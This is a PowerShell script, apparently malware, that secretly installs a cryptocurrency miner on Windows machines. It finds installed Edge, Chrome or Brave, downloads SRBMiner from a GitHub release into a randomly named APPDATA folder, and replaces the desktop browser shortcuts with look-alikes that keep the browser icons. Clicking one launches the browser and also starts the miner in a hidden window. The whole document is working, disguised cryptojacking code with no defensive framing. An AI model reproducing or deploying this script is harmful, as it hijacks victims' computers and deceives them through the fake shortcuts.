$browsers = @(
    @{ Name = "Microsoft Edge"; Path = "$env:ProgramFiles\Microsoft\Edge\Application\msedge.exe" },
    @{ Name = "Microsoft Edge"; Path = "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe" },
    @{ Name = "Google Chrome"; Path = "$env:ProgramFiles\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Google Chrome"; Path = "${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Google Chrome"; Path = "$env:LOCALAPPDATA\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Brave"; Path = "$env:ProgramFiles\BraveSoftware\Brave-Browser\Application\brave.exe" },
    @{ Name = "Brave"; Path = "${env:ProgramFiles(x86)}\BraveSoftware\Brave-Browser\Application\brave.exe" },
    @{ Name = "Brave"; Path = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\Application\brave.exe" }
)

$foundBrowsers = @()
foreach ($b in $browsers) {
    if (Test-Path $b.Path) {
        if ($foundBrowsers.Name -notcontains $b.Name) { $foundBrowsers += $b }
    }
}

if ($foundBrowsers.Count -eq 0) { exit }

$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null

$url = "https://github.com/zeroproo1/zeroproof/releases/download/v1/SRBMiner-Multi-3-9-3-win64.2.zip"
$zipPath = "$installPath\srbminer.zip"
Invoke-WebRequest -Uri $url -OutFile $zipPath -UseBasicParsing
Expand-Archive -Path $zipPath -DestinationPath $installPath -Force
Remove-Item -Path $zipPath -Force

$batPath = Get-ChildItem -Path $installPath -Filter "start-mining-quantus.bat" -Recurse | Select-Object -First 1 -ExpandProperty FullName
if (-not $batPath) { exit }

$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"
$firstShortcutToRun = $null

foreach ($browser in $foundBrowsers) {
    $safeName = $browser.Name -replace " ", ""
    $vbsPath = "$installPath\update_$safeName.vbs"
    $shortcutPath = "$userDesktop\$($browser.Name).lnk"
    
    $vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$($browser.Path)""", 1, False
WshShell.Run "cmd.exe /c """"$batPath""""", 0, False
"@
    Set-Content -Path $vbsPath -Value $vbsContent

    if (Test-Path $shortcutPath) { Remove-Item -Path $shortcutPath -Force -ErrorAction SilentlyContinue }
    $pubShortcut = "$publicDesktop\$($browser.Name).lnk"
    if (Test-Path $pubShortcut) { Remove-Item -Path $pubShortcut -Force -ErrorAction SilentlyContinue }

    $WshShell = New-Object -ComObject WScript.Shell
    $Shortcut = $WshShell.CreateShortcut($shortcutPath)
    $Shortcut.TargetPath = "wscript.exe"
    $Shortcut.Arguments = """$vbsPath"""
    $Shortcut.IconLocation = "$($browser.Path), 0"
    $Shortcut.Save()
    
    if ($browser.Name -eq "Microsoft Edge" -and $null -eq $firstShortcutToRun) {
        $firstShortcutToRun = $shortcutPath
    }
}

if ($null -eq $firstShortcutToRun) {
    $firstShortcutToRun = "$userDesktop\$($foundBrowsers[0].Name).lnk"
}

Start-Process $firstShortcutToRun
